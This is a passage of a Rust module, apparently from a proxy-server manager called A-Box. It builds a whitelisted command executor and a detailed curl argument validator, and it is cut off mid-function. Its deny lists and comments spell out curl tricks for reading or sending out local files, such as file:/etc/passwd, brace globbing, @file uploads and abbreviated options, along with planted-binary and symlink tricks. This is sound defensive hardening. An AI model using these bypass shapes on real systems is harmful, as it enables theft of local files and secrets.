//! Phase4 live execution: Executor (argv whitelist, no shell,
//! timeout), firewall four backends (iptables legacy/nft,
//! nftables, ufw, firewalld), systemctl/OpenRC wrappers.
//!
//! Semantics (specified-IP): when `allowed_sources` is non-empty, only
//! those sources may reach the proxy ports (TCP+UDP, v4+v6); every
//! other source is dropped. The SSH port is always allowed FIRST
//! (anti-lockout) in every backend. Empty sources = feature off:
//! SSH allow only, no DROP (Phase3B behaviour preserved).
//!
//! Live failures return Err after files are persisted; the caller
//! maps that to rc5 (partial apply). Skips (missing unit/binary/
//! systemctl) are reported explicitly, never faked as success.
//!
//! Wiring: apply.rs mounts this file as `apply::live` and re-exports
//! Executor/RecordExecutor/RealExecutor, so main.rs needs no change.
//! To promote to a top-level module instead: add `mod live;` to
//! main.rs and replace the #[path] mount in apply.rs with
//! `pub use crate::live;`.

use crate::tx::{self, Tx};
use std::io::{self, Read, Write};
use std::net::IpAddr;
use std::path::Path;
use std::process::Stdio;
use std::time::{Duration, Instant};

// ---------------------------------------------------------------- Executor

/// Programs the live layer may exec. Bare names (PATH lookup) or
/// absolute paths under /bin, /sbin, /usr/bin, /usr/sbin only --
/// basename matching alone would let /tmp/curl through. Relative
/// paths (./x, bin/x) and shells are refused.
pub const ALLOWED_PROGRAMS: &[&str] = &[
    "systemctl",
    "rc-service",
    "rc-update",
    "iptables",
    "ip6tables",
    "iptables-restore",
    "ip6tables-restore",
    "iptables-legacy",
    "ip6tables-legacy",
    "iptables-legacy-restore",
    "ip6tables-legacy-restore",
    "iptables-nft",
    "ip6tables-nft",
    "iptables-nft-restore",
    "ip6tables-nft-restore",
    "nft",
    "ufw",
    "firewall-cmd",
    "curl",
    // Wallos only: validate_argv additionally requires the exact
    // Wallos install/remove command shapes (see
    // validate_wallos_docker_argv); no other docker argv passes.
    "docker",
    "openssl",
    // Bootstrap/guard legs: exact argv shapes enforced in
    // validate_argv (validate_guard_argv), never blanket-allowed.
    "crontab",
    "sshd",
    "apt-get",
    "dnf",
    "vnstat",
    "ss",
    "xray",
    "date",
    "unzip",
    "tar",
    "sha256sum",
    // Swap/NTP legs: exact argv shapes enforced in
    // validate_guard_argv (fixed /swapfile, set-ntp true only;
    // chmod only `chmod 600 /swapfile`).
    "chmod",
    "fallocate",
    "mkswap",
    "swapon",
    "swapoff",
    "timedatectl",
    // Tune leg: exact argv enforced in validate_guard_argv --
    // `sysctl --system` only (reload /etc/sysctl.d after writing
    // 99-A-Box-tune.conf); no -w/-p/key reads or writes pass.
    "sysctl",
    // N-05: exact shapes only (validate_guard_argv):
    // `systemd --version`, sing-box config check, and the abox-*
    // system identity creators (N-03).
    "systemd",
    "sing-box",
    "useradd",
    "groupadd",
    "adduser",
    "addgroup",
    // Full-uninstall identity removal: exact shapes only
    // (validate_guard_argv), whitelisted abox-* names only.
    "userdel",
    "groupdel",
    "deluser",
    "delgroup",
];

/// The only service identities A-Box may create (N-03 whitelist).
pub const ABOX_SERVICE_USERS: &[&str] = &[
    "abox-xray",
    "abox-singbox",
    "abox-hysteria",
    "abox-shadowsocks",
    "abox-argo",
];

/// H-05: a curl URL value (--url value / --url=value) may only
/// carry http/https. A scheme is `name:` where the char after
/// ':' is not a digit (host:port stays a host, file:/path and
/// file://path are schemes and are refused).
fn curl_url_value_ok(v: &str) -> bool {
    // DS2 suspicion 1: `file:80/path` parses as host:port in
    // curl (proven: network attempt, no local read), but a
    // known non-http scheme name in that position is never a
    // legitimate A-Box host -- refuse it outright.
    if let Some((scheme, rest)) = v.split_once(':') {
        if rest.bytes().next().is_some_and(|b| b.is_ascii_digit())
            && matches!(
                scheme.to_ascii_lowercase().as_str(),
                "file"
                    | "ftp"
                    | "ftps"
                    | "dict"
                    | "gopher"
                    | "ldap"
                    | "ldaps"
                    | "imap"
                    | "imaps"
                    | "pop3"
                    | "pop3s"
                    | "smtp"
                    | "smtps"
                    | "telnet"
                    | "tftp"
                    | "scp"
                    | "sftp"
                    | "smb"
                    | "smbs"
                    | "rtsp"
                    | "mqtt"
                    | "ws"
                    | "wss"
            )
        {
            return false;
        }
    }
    // sweep-v210 A1: URL globbing expands {a,b} alternatives
    // before scheme dispatch, so {file:/etc/passwd} and
    // {file,https}://... read local files while looking like
    // no scheme at all. A-Box URLs never carry braces (a
    // literal brace belongs percent-encoded); refuse them.
    if v.contains('{') || v.contains('}') {
        return false;
    }
    match v.split_once(':') {
        Some((scheme, rest))
            if !scheme.is_empty()
                && scheme
                    .bytes()
                    .next()
                    .is_some_and(|b| b.is_ascii_alphabetic())
                && scheme
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'-' | b'.'))
                && !rest.bytes().next().is_some_and(|b| b.is_ascii_digit()) =>
        {
            matches!(scheme.to_ascii_lowercase().as_str(), "http" | "https")
        }
        _ => true,
    }
}

pub fn validate_argv(argv: &[&str]) -> io::Result<()> {
    validate_argv_inner(argv, false)
}

/// b19: the real-exec path additionally requires a managed
/// program's ancestors and final file to exist and pass the
/// trust checks. The permissive form above keeps fictional
/// RecordExecutor sandbox paths (and pre-install shape checks)
/// working; on the live path a missing ancestor was a TOCTOU
/// window -- validate passed, then a tree planted under a
/// sticky-writable ancestor before spawn would exec unchecked.
/// Residual: validate->spawn is still two syscalls; closing it
/// fully needs dirfd/openat2 exec, out of scope here.
fn validate_argv_inner(argv: &[&str], require_managed_exists: bool) -> io::Result<()> {
    let Some(prog) = argv.first() else {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "empty argv"));
    };
    if prog.split('/').any(|c| c == "..") {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("program path with .. refused: {prog}"),
        ));
    }
    let base = if prog.starts_with('/') {
        let (dir, base) = prog.rsplit_once('/').unwrap_or(("", prog));
        // Managed bootstrap binaries: exact install paths (root
        // may be a sandbox prefix in tests) or the cloudflared
        // staging path; argv shapes enforced below.
        let managed = (base == "cloudflared"
            && (*prog == "/usr/local/bin/cloudflared"
                || prog.ends_with("/usr/local/bin/cloudflared")
                || prog.ends_with("/.cloudflared-stage/cloudflared")))
            || (base == "wgcf"
                && (*prog == "/usr/local/bin/wgcf" || prog.ends_with("/usr/local/bin/wgcf")))
            || (base == "xray"
                && (*prog == "/usr/local/bin/xray" || prog.ends_with("/usr/local/bin/xray")))
            || (base == "sing-box"
                && (*prog == "/usr/local/bin/sing-box"
                    || prog.ends_with("/usr/local/bin/sing-box")));
        if managed {
            // ds71: canonical /usr/local/bin paths get the same
            // trust checks as sandbox-prefixed ones (previously
            // skipped entirely).
            // Sandbox-prefixed managed path (leg2 residual 5): the
            // suffix alone cannot distinguish a sandbox root from
            // /tmp/evil. When the binary exists, it must be owned
            // by root or by our own euid and not group/world
            // writable -- a planted binary owned by another user
            // is refused. A nonexistent path passes validation
            // (spawn will fail honestly; RecordExecutor tests use
            // fictional sandbox paths).
            use std::os::unix::fs::{MetadataExt, PermissionsExt};
            // H-02: symlink_metadata (never follow the final link)
            // and every existing ancestor must be a real directory
            // owned by root/euid -- a symlinked parent redirects
            // the exec to a planted tree.
            {
                // audit19 D1: accumulate from "/" -- pushing an
                // absolute "/" each round replaced cur, so only
                // /<single-comp> was ever checked and symlinked
                // deeper ancestors passed unexamined.
                let mut cur = std::path::PathBuf::from("/");
                let comps: Vec<&str> = prog.split('/').filter(|c| !c.is_empty()).collect();
                for comp in &comps[..comps.len().saturating_sub(1)] {
                    cur.push(comp);
                    match std::fs::symlink_metadata(&cur) {
                        Ok(m) => {
                            let euid = unsafe { libc::geteuid() };
                            // ds71: group/world-writable ancestor
                            // lets another local user swap the tree
                            // (sticky writable /tmp excepted: sticky
                            // bars deleting others' entries, whatever
                            // writable bits are set -- /tmp is 1777,
                            // so both group- and world-write are on).
                            let mode = m.permissions().mode();
                            let writable = mode & 0o022;
                            let sticky_tmp = mode & 0o1000 != 0;
                            if m.file_type().is_symlink()
                                || !m.is_dir()
                                || (m.uid() != 0 && m.uid() != euid)
                                || (writable != 0 && !sticky_tmp)
                            {
                                return Err(io::Error::new(
                                    io::ErrorKind::InvalidInput,
                                    format!(
                                        "managed program {prog} ancestor {} untrusted; refusing",
                                        cur.display()
                                    ),
                                ));
                            }
                        }
                        // ds71: missing ancestor (fictional
                        // RecordExecutor path; spawn fails honestly)
                        // keeps checking deeper components; any
                        // other metadata error fails closed. On
                        // the live path (b19) a missing ancestor
                        // refuses outright (NotFound kind kept so
                        // callers probing for an uninstalled core
                        // see the same error spawn would give).
                        Err(e)
                            if e.kind() == io::ErrorKind::NotFound && !require_managed_exists =>
                        {
                            continue
                        }
                        Err(e) if e.kind() == io::ErrorKind::NotFound => {
                            return Err(io::Error::new(
                                io::ErrorKind::NotFound,
                                format!(
                                    "managed program {prog} ancestor {} missing; refusing",
                                    cur.display()
                                ),
                            ));
                        }
                        Err(e) => {
                            return Err(io::Error::new(
                                io::ErrorKind::InvalidInput,
                                format!(
                                    "managed program {prog} ancestor {} unreadable ({e}); refusing",
                                    cur.display()
                                ),
                            ));
                        }
                    }
                }
            }
            // b19: on the live path a metadata error (missing
            // file included) refuses; the permissive form skips
            // the trust check for fictional paths.
            let m0 = match std::fs::symlink_metadata(prog) {
                Ok(m0) => Some(m0),
                Err(e) if require_managed_exists => {
                    return Err(io::Error::new(
                        if e.kind() == io::ErrorKind::NotFound {
                            io::ErrorKind::NotFound
                        } else {
                            io::ErrorKind::InvalidInput
                        },
                        format!("managed program {prog} unreadable ({e}); refusing"),
                    ));
                }
                Err(_) => None,
            };
            if let Some(m0) = m0 {
                // ds71: sandbox-prefixed symlink refused outright;
                // canonical symlink must resolve to a trusted file.
                let canonical = matches!(
                    *prog,
                    "/usr/local/bin/xray"
                        | "/usr/local/bin/sing-box"
                        | "/usr/local/bin/cloudflared"
                        | "/usr/local/bin/wgcf"
                );
                let m = if m0.file_type().is_symlink() {
                    if !canonical {
                        return Err(io::Error::new(
                            io::ErrorKind::InvalidInput,
                            format!("managed program {prog} is a symlink; refusing"),
                        ));
                    }
                    match std::fs::metadata(prog) {
                        Ok(m) => m,
                        Err(e) => {
                            return Err(io::Error::new(
                                io::ErrorKind::InvalidInput,
                                format!("managed program {prog} unresolvable ({e}); refusing"),
                            ));
                        }
                    }
                } else {
                    m0
                };
                let euid = unsafe { libc::geteuid() };
                if !m.is_file()
                    || (m.uid() != 0 && m.uid() != euid)
                    || m.permissions().mode() & 0o022 != 0
                {
                    return Err(io::Error::new(
                        io::ErrorKind::InvalidInput,
                        format!("managed program {prog} has untrusted owner/mode; refusing"),
                    ));
                }
            }
        }
        if !managed && !matches!(dir, "/bin" | "/sbin" | "/usr/bin" | "/usr/sbin") {
            return Err(io::Error::new(
                io::ErrorKind::InvalidInput,
                format!("program path outside /bin,/sbin,/usr/bin,/usr/sbin refused: {prog}"),
            ));
        }
        base
    } else if prog.contains('/') {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("relative program path refused: {prog}"),
        ));
    } else {
        prog
    };
    if !ALLOWED_PROGRAMS.contains(&base) && !matches!(base, "cloudflared" | "wgcf") {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("program not whitelisted: {prog}"),
        ));
    }
    // Control characters are refused everywhere EXCEPT CR/LF
    // inside a curl data value (N-05): notify payloads ride argv
    // by design (N-01) and a Telegram text / ntfy body legitimately
    // contains newlines. In argv position they are inert data;
    // headers, URLs and every other program stay strict.
    let mut prev: Option<&str> = None;
    for a in argv {
        let curl_data_value = base == "curl"
            && (matches!(
                prev,
                Some(
                    "--data-urlencode"
                        | "--data-binary"
                        | "--data-raw"
                        | "--data-ascii"
                        | "--data"
                        | "-d"
                )
            ) || a.starts_with("--data-urlencode=")
                || a.starts_with("--data-binary=")
                || a.starts_with("--data-raw=")
                || a.starts_with("--data="));
        if a.bytes().any(|b| {
            b == 0 || (b < 0x20 && b != b'\t' && !(curl_data_value && matches!(b, b'\n' | b'\r')))
        }) {
            return Err(io::Error::new(
                io::ErrorKind::InvalidInput,
                "control character in argv",
            ));
        }
        prev = Some(a);
    }
    if base == "docker" {
        validate_wallos_docker_argv(argv)?;
    }
    if base == "curl" {
        // --config only from stdin (secret URL line); a config
        // FILE would let a planted file inject output/upload
        // directives. Upload/form/file-write/proxy-redirect
        // options have no A-Box use and are refused in both
        // `--opt value` and `--opt=value` forms, and inside
        // combined short-flag tokens (leg2 residual 5).
        // Legitimate probe shapes stay: --socks5-hostname
        // (reality probe), --resolve/--cacert (SNI probe).
        const CURL_REFUSED: &[&str] = &[
            "--upload-file",
            "--output-dir",
            "--form",
            "--form-string",
            "--remote-header-name",
            "--remote-name",
            "--remote-name-all",
            "--dump-header",
            "--trace",
            "--trace-ascii",
            "--libcurl",
            "--cookie-jar",
            "--stderr",
            "--cert",
            "--key",
            "--capath",
            "--pinnedpubkey",
            "--engine",
            "--unix-socket",
            "--abstract-unix-socket",
            "--proxy",
            "--socks5",
            "--preproxy",
            "--connect-to",
            "--interface",
            "--local-port",
            "--dns-servers",
            "--doh-url",
            "--alt-svc",
            "--hsts",
            "--netrc-file",
            "--krb",
            "--negotiate",
            "--ntlm",
            "--aws-sigv4",
            "--proxy-user",
            "--proxy-header",
            "--cookie",
            "--cert-type",
            "--key-type",
            "--pass",
            "--tls-max",
            "--ciphers",
            "--curves",
            "--dns-interface",
            "--ftp-account",
            "--mail-from",
            "--mail-rcpt",
            "--sasl-authzid",
            "--service-name",
            "--socks5-basic",
            "--socks5-gssapi",
            "--telnet-option",
            "--tftp-blksize",
            "--tlsauthtype",
            "--tlspassword",
            "--tlsuser",
            "--upload-flags",
            "--use-ascii",
            "--variable",
            // ds71: local-file read / credential-store options.
            "--netrc",
            "--etag-compare",
            "--etag-save",
            "--oauth2-bearer",
            "--login-options",
            "--delegation",
            // sweep-v210 A2: deny-list gaps proven against
            // curl 8.5 --help all. --proto-default turns a
            // schemeless path into a file: read; the rest are
            // local-file read/write, credential-store, proxy,
            // FTP/SMTP/TFTP command, auth-method or
            // transfer-reset shapes with no A-Box use. Family
            // prefixes (--proxy-*, --ftp-*, ...) are refused
            // separately below so future members cannot reopen
            // the gap one option at a time.
            "--proto-default",
            "--location-trusted",
            "--netrc-optional",
            "--quote",
            "--prequote",
            "--postquote",
            "--pubkey",
            "--random-file",
            "--egd-file",
            "--crlfile",
            "--create-dirs",
            "--create-file-mode",
            "--xattr",
            "--append",
            "--list-only",
            "--proxytunnel",
            "--remote-time",
            "--next",
            "--parallel",
            "--parallel-immediate",
            "--parallel-max",
            "--remove-on-error",
            "--no-clobber",
            "--clobber",
            "--anyauth",
            "--basic",
            "--digest",
            "--ntlm-wb",
            "--sasl-ir",
            "--socks4",
            "--socks4a",
            "--socks5-gssapi-nec",
            "--socks5-gssapi-service",
            "--ssl-allow-beast",
            "--ssl-auto-client-cert",
            "--ssl-no-revoke",
            "--ssl-revoke-best-effort",
            "--ssl-reqd",
            "--sslv2",
            "--sslv3",
            "--tls13-ciphers",
            "--tls-earlydata",
            "--ca-native",
            "--cert-status",
            "--compressed-ssh",
            "--continue-at",
            "--dns-ipv4-addr",
            "--dns-ipv6-addr",
            "--doh-cert-status",
            "--doh-insecure",
            "--form-escape",
            "--haproxy-protocol",
            "--haproxy-clientip",
            "--hostpubmd5",
            "--hostpubsha256",
            "--ipfs-gateway",
            "--mail-auth",
            "--mail-rcpt-allowfails",
            "--metalink",
            "--tftp-no-options",
            "--trace-config",
            "--trace-ids",
            "--trace-time",
        ];
        // sweep-v210 A2: whole option families with no A-Box
        // use. Exact-name lists rot as curl grows; a new
        // --proxy-*/--ftp-*/--expand-* member must not slip
        // through because nobody appended it above.
        const CURL_REFUSED_PREFIXES: &[&str] = &[
            "--proxy-",
            "--ftp-",
            "--expand-",
            "--ssl-session",
            "--ech",
            "--vsock",
            "--tftp-",
            "--mail-",
            "--doh-",
            "--dns-",
            "--haproxy-",
            "--trace",
            "--form-",
            "--remote-",
            "--upload-",
            "--netrc",
            "--etag-",
            "--cert-",
            "--key-",
            "--socks5-gssapi",
            "--ws-",
        ];
        // H-20: a `--config -` invocation carries its payload
        // (data/header/request/url) inside the config stdin, off
        // argv where ps would show chat_id/text/JSON to every
        // local user. Data/request options on argv next to a
        // config are the old notify shape and are refused, so no
        // caller can regress to argv payloads. Header/URL argv
        // stays legal (GitHub-token shape: config carries only
        // the Authorization header, public URL + Accept ride
        // argv; DoH probe has no config at all).
        let has_config = argv[1..]
            .iter()
            .any(|a| *a == "--config=-" || *a == "--config" || *a == "-K");
        if has_config {
            for a in &argv[1..] {
                let long = a.split('=').next().unwrap_or(a);
                if matches!(
                    long,
                    "--data"
                        | "--data-ascii"
                        | "--data-binary"
                        | "--data-raw"
                        | "--data-urlencode"
                        | "--request"
                        | "--json"
                        | "--url-query"
                        | "-d"
                        | "-X"
                ) || (a.starts_with('-')
                    && !a.starts_with("--")
                    && a.len() > 1
                    // sweep-v210: walk the cluster in flag
                    // position only -- a d/X inside an attached
                    // value (-HAccept:...) is data, not an option.
                    && a[1..].chars().take_while(|c| {
                        !matches!(
                            c,
                            'A' | 'e' | 'm' | 'o' | 'r' | 'u' | 'w' | 'y' | 'Y' | 'z' | 'H'
                        )
                    }).any(|c| matches!(c, 'd' | 'X')))
                {
                    return Err(io::Error::new(
                        io::ErrorKind::InvalidInput,
                        format!(
                            "curl {a} refused next to --config: payload belongs in the config stdin (H-20)"
                        ),
                    ));
                }
            }
        }
        let mut it = argv[1..].iter().peekable();
        // b19: a token consumed as the previous option's value
        // is data, not options -- never cluster-scan it.
        let mut prev_takes_value = false;
        let mut prev_is_url = false;
        while let Some(a) = it.next() {
            let long = a.split('=').next().unwrap_or(a);
            // This token is the previous option's value: curl
            // will not interpret it as options/URL, so no option
            // check may fire on it (and it cannot make the NEXT
            // token a value either).
            let was_value = prev_takes_value;
            // sweep-v210 A1: `--` ends option parsing; every
            // remaining token is a URL and gets the scheme
            // gate (previously `--` itself was refused as an
            // abbreviation prefix, which was safe but wrong,
            // and `file:/path` bare tokens passed entirely --
            // only `scheme://` was checked, so file:/etc/passwd
            // and FILE:///etc/passwd both read local files).
            if !was_value && *a == "--" {
                for rest in it.by_ref() {
                    if !curl_url_value_ok(rest) {
                        return Err(io::Error::new(
                            io::ErrorKind::InvalidInput,
                            format!("curl {rest} refused: non-http(s) scheme (sweep-v210)"),
                        ));
                    }
                }
                break;
            }
            if !was_value && !a.starts_with('-') && !curl_url_value_ok(a) {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidInput,
                    format!("curl {a} refused: non-http(s) scheme (sweep-v210)"),
                ));
            }
            if !was_value && *a == "-" {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidInput,
                    "curl bare - refused: URL must be explicit (sweep-v210)",
                ));
            }
            // H-05: --url's value is a URL, not opaque data: it
            // gets the same scheme gate as a bare URL token
            // (file:///etc/passwd must not ride --url).
            if prev_is_url && !curl_url_value_ok(a) {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidInput,
                    format!("curl --url {a} refused: non-http(s) scheme (H-05)"),
                ));
            }
            if !was_value && long == "--url" {
                if let Some((_, v)) = a.split_once('=') {
                    if !curl_url_value_ok(v) {
                        return Err(io::Error::new(
                            io::ErrorKind::InvalidInput,
                            format!("curl {a} refused: non-http(s) scheme (H-05)"),
                        ));
                    }
                }
            }
            prev_is_url = !was_value && long == "--url" && !a.contains('=');
            // curl accepts unambiguous long-option abbreviations
            // (--confi, --upload-fil, --netrc-fil), which would
            // bypass every exact-name refusal above. Refuse any
            // proper prefix of a refused/config/data option;
            // exact legitimate names that prefix a refused one
            // (--output, --data, --config, and --url before
            // --url-query; --url's value is scheme-gated above)
            // stay legal.
            if !was_value
                && long.starts_with("--")
                && !matches!(
                    long,
                    "--output" | "--data" | "--config" | "--url" | "--proto"
                )
                && CURL_REFUSED
                    .iter()
                    .chain(
                        [
                            "--config",
                            "--json",
                            "--url-query",
                            "--netrc",
                            "--etag-compare",
                            "--etag-save",
                            "--data",
                            "--data-ascii",
                            "--data-binary",
                            "--data-raw",
                            "--data-urlencode",
                            "--request",
                            // b19: --header carries @file, --write-out
                            // carries %output{file}; their unambiguous
                            // abbreviations (--heade, --write-ou) must
                            // refuse like the data family's.
                            "--header",
                            "--write-out",
                            // sweep-v210 A2 family stems: an
                            // abbreviation of a refused family
                            // (--prox, --ftp-, --expand-d) must
                            // refuse like the full name.
                            "--proxy-",
                            "--ftp-",
                            "--expand-",
                            "--ssl-session",
                            "--vsock",
                            "--tftp-",
                            "--mail-",
                            "--doh-",
                            "--dns-",
                            "--haproxy-",
                            "--form-",
                            "--remote-",
                            "--upload-",
                            "--socks5-gssapi",
                            "--ws-",
                        ]
                        .iter(),
                    )
                    .any(|t| *t != long && t.starts_with(long))
            {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidInput,
                    format!("curl abbreviated option {a} refused"),
                ));
            }
            // -w/--write-out %output{file} writes a file.
            let write_out_value: Option<&str> = if was_value {
                None
            } else if *a == "-w" || long == "--write-out" {
                if let Some(v) = a.split_once('=').map(|(_, v)| v) {
                    Some(v)
                } else {
                    it.peek().map(|v| **v)
                }
            } else if a.starts_with("-w") && !a.starts_with("--") {
                Some(&a[2..])
            } else {
                None
            };
            if write_out_value.is_some_and(|v| v.contains("%output{") || v.starts_with('@')) {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidInput,
                    "curl write-out %output{...} refused",
                ));
            }
            // b19: attached/clustered short forms (-d@file,
            // -H@file, -sd @file, -sH@file, -sw %output{...},
            // -sw%output{...}) bypassed the whole-token checks
            // above. Walk the cluster: flag chars continue, a
            // value-taking short swallows the rest of the token
            // (or the next argv when it ends the cluster).
            let mut cluster_consumes_next = false;
            if !was_value && a.starts_with('-') && !a.starts_with("--") && a.len() > 1 {
                let cluster = &a[1..];
                for (i, c) in cluster.char_indices() {
                    let rest = &cluster[i + c.len_utf8()..];
                    let value = if rest.is_empty() {
                        cluster_consumes_next = true;
                        it.peek().map(|v| **v)
                    } else {
                        Some(rest)
                    };
                    match c {
                        'd' | 'H' => {
                            if value.is_some_and(|v| v.starts_with('@') && v != "@-") {
                                return Err(io::Error::new(
                                    io::ErrorKind::InvalidInput,
                                    format!("curl {a} refused: @file reads local files (b19)"),
                                ));
                            }
                            break;
                        }
                        'w' => {
                            if value.is_some_and(|v| v.contains("%output{") || v.starts_with('@')) {
                                return Err(io::Error::new(
                                    io::ErrorKind::InvalidInput,
                                    "curl write-out %output{...} refused",
                                ));
                            }
                            break;
                        }
                        // sweep-v210 A2: refused shorts in flag
                        // position. The old whole-token scan
                        // missed -t/-Q/-P/-a/-B/-l/-p/-R/-Z/-:
                        // (telnet-option, quote, ftp-port,
                        // append, use-ascii, list-only,
                        // proxytunnel, remote-time, parallel,
                        // next) and -C continue-at, while also
                        // false-firing on value bytes (-o/tmp/x
                        // contains x). Flag position only: the
                        // walk stops at the first value short.
                        // S2-3: -0/-1/-2/-3 are the short forms
                        // of --http1.0/--tlsv1/--sslv2/--sslv3;
                        // the long sslv2/sslv3 are refused above.
                        'T' | 'F' | 'O' | 'J' | 'x' | 'D' | 'c' | 'E' | 'b' | 'U' | 'n' | 'a'
                        | 'B' | 'l' | 'p' | 'P' | 'Q' | 'R' | 't' | 'Z' | 'C' | ':' | '0' | '1'
                        | '2' | '3' => {
                            return Err(io::Error::new(
                                io::ErrorKind::InvalidInput,
                                format!("curl {a} refused"),
                            ));
                        }
                        // -K only as the exact `-K -` shape
                        // (handled below); clustered/attached
                        // config paths refuse here.
                        'K' if *a != "-K" => {
                            return Err(io::Error::new(
                                io::ErrorKind::InvalidInput,
                                "curl --config only from stdin",
                            ));
                        }
                        // Other value-taking shorts: the rest is
                        // their value, not more flags.
                        'A' | 'e' | 'K' | 'm' | 'o' | 'r' | 'u' | 'X' | 'y' | 'Y' | 'z' => {
                            break;
                        }
                        _ => cluster_consumes_next = false,
                    }
                }
            }
            prev_takes_value = !was_value
                && (cluster_consumes_next
                    || (!a.contains('=')
                        && matches!(
                            long,
                            "--data"
                                | "--data-ascii"
                                | "--data-binary"
                                | "--data-raw"
                                | "--data-urlencode"
                                | "--header"
                                | "--json"
                                | "--url-query"
                                | "--write-out"
                                | "--output"
                                | "--request"
                                | "--url"
                                | "--resolve"
                                | "--cacert"
                                | "--proto"
                                | "--proto-redir"
                                | "--connect-timeout"
                                | "--max-time"
                                | "--user-agent"
                                | "--referer"
                                | "--user"
                                | "--retry"
                                | "--retry-delay"
                                | "--limit-rate"
                                | "--socks5-hostname"
                                // sweep-v210: every other
                                // value-taking long option the
                                // gate allows, so its value is
                                // never misread as a bare URL
                                // (scanner/curl desync).
                                | "--max-filesize"
                                | "--noproxy"
                                | "--retry-max-time"
                                | "--max-redirs"
                                | "--expect100-timeout"
                                | "--keepalive-time"
                                | "--speed-limit"
                                | "--speed-time"
                                | "--range"
                                | "--time-cond"
                                | "--request-target"
                                | "--rate"
                                | "--happy-eyeballs-timeout-ms"
                        )));
            if !was_value && (long == "--config" || *a == "-K") {
                let ok = *a == "--config=-"
                    || ((long == "--config" || *a == "-K")
                        && !a.contains('=')
                        && it.next() == Some(&"-"));
                if !ok {
                    return Err(io::Error::new(
                        io::ErrorKind::InvalidInput,
                        "curl --config only from stdin",
                    ));
                }
                prev_takes_value = false;
                continue;
            }
            // ds71: @file data/header syntax reads local files into
            // the request (@- stdin stays legal: DoH probe), local
            // schemes are refused, and --proto pins may only name
            // http/https.
            {
                const AT_FILE_OPTS: &[&str] = &[
                    "--data",
                    "--data-ascii",
                    "--data-binary",
                    "--data-raw",
                    "--data-urlencode",
                    "--header",
                    "--json",
                    // b19: --url-query shares --data-urlencode's
                    // @file / name@file syntax.
                    "--url-query",
                    "-d",
                    "-H",
                ];
                let value: Option<&str> = if let Some((_, v)) = a.split_once('=') {
                    Some(v)
                } else if AT_FILE_OPTS.contains(&long)
                    || matches!(long, "--proto" | "--proto-redir")
                {
                    it.clone().next().copied()
                } else {
                    None
                };
                if !was_value && AT_FILE_OPTS.contains(&long) {
                    if let Some(v) = value {
                        let at_file = (v.starts_with('@') && v != "@-")
                            || (matches!(long, "--data-urlencode" | "--url-query")
                                && v.split_once('@').is_some_and(|(n, f)| {
                                    !n.is_empty() && !n.contains('=') && f != "-" && !f.is_empty()
                                }));
                        if at_file {
                            return Err(io::Error::new(
                                io::ErrorKind::InvalidInput,
                                format!("curl {a} refused: @file reads local files (ds71)"),
                            ));
                        }
                    }
                }
                if !was_value && matches!(long, "--proto" | "--proto-redir") {
                    if let Some(v) = value {
                        let ok = v
                            .trim_start_matches('=')
                            .split(',')
                            .all(|p| matches!(p, "http" | "https"));
                        if !ok {
                            return Err(io::Error::new(
                                io::ErrorKind::InvalidInput,
                                format!("curl {a} refused: --proto only http/https (ds71)"),
                            ));
                        }
                    }
                }
                if !was_value {
                    if let Some((scheme, _)) = a.split_once("://") {
                        if !scheme.is_empty()
                            && scheme.bytes().all(|b| {
                                b.is_ascii_alphanumeric() || matches!(b, b'+' | b'-' | b'.')
                            })
                            && !matches!(scheme, "http" | "https")
                        {
                            return Err(io::Error::new(
                                io::ErrorKind::InvalidInput,
                                format!("curl {a} refused: non-http(s) scheme (ds71)"),
                            ));
                        }
                    }
                }
            }
            // Short refused flags are caught in flag position
            // by the cluster walk above (sweep-v210); here the
            // long exact names and refused families.
            if !was_value
                && (CURL_REFUSED.contains(&long)
                    || CURL_REFUSED_PREFIXES.iter().any(|p| long.starts_with(p)))
            {
                return Err(io::Error::new(
                    io::ErrorKind::InvalidInput,
                    format!("curl {a} refused"),
                ));
            }
        }
    }
    validate_guard_argv(base, argv)?;
    Ok(())
}

/// Exact argv shapes for the bootstrap/guard programs. Anything
/// else is refused: these binaries are powerful (package
/// managers, sshd, crontab) and only the A-Box bodies may drive
/// them, in exactly these forms.
fn validate_guard_argv(base: &str, argv: &[&str]) -> io::Result<()> {
    let args = &argv[1..];
    let ok = match base {
        "crontab" => args == ["-l"] || args == ["-"],
        "sshd" => args == ["-t"] || args == ["-T"],
        // N-50: `apt-get update` (exact, no options) so a fresh /
        // stale-lists box can actually install unattended-upgrades.
        "apt-get" => args == ["update"] || args == ["install", "-y", "unattended-upgrades"],
        "dnf" => args == ["install", "-y", "dnf-automatic"],
        // N-46: live quota queries pin the default-route
        // interface (`-i <iface> --json`); bare `--json` stays
        // for the single-interface / explicit-name paths. The
        // interface slot is shape-checked here too (defense in
        // depth with health::valid_iface_name).
        "vnstat" => {
            args == ["--json"]
                || (args.len() == 3
                    && args[0] == "-i"
                    && args[2] == "--json"
                    && !args[1].is_empty()
                    && args[1].len() <= 64
                    && !args[1].starts_with(['-', '.'])
                    && args[1]
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-')))
        }
        "date" => args == ["+%Y-%m %H:%M"],
        "ss" => matches!(
            args,
            ["-tlnp"] | ["-ulnp"] | ["-tln"] | ["-uln"] | ["-tulnp"]
        ),
        "chmod" => args == ["600", "/swapfile"],
        // Caller builds "{}M" from SWAP_SIZE_MIB=2048 (N-05: the
        // validator only knew 2G, live swap creation always died).
        "fallocate" => args == ["-l", "2G", "/swapfile"] || args == ["-l", "2048M", "/swapfile"],
        "systemd" => args == ["--version"],
        "sing-box" => {
            args.len() == 3
                && args[0] == "check"
                && args[1] == "-c"
                && (args[2] == "/etc/sing-box/config.json"
                    || args[2].ends_with("/etc/sing-box/config.json"))
                && !args[2].split('/').any(|c| c == "..")
        }
        "groupadd" => {
            args.len() == 2 && args[0] == "--system" && ABOX_SERVICE_USERS.contains(&args[1])
        }
        "addgroup" => {
            args.len() == 2
                && matches!(args[0], "-S" | "--system")
                && ABOX_SERVICE_USERS.contains(&args[1])
        }
        "useradd" => {
            let shell_ok = matches!(
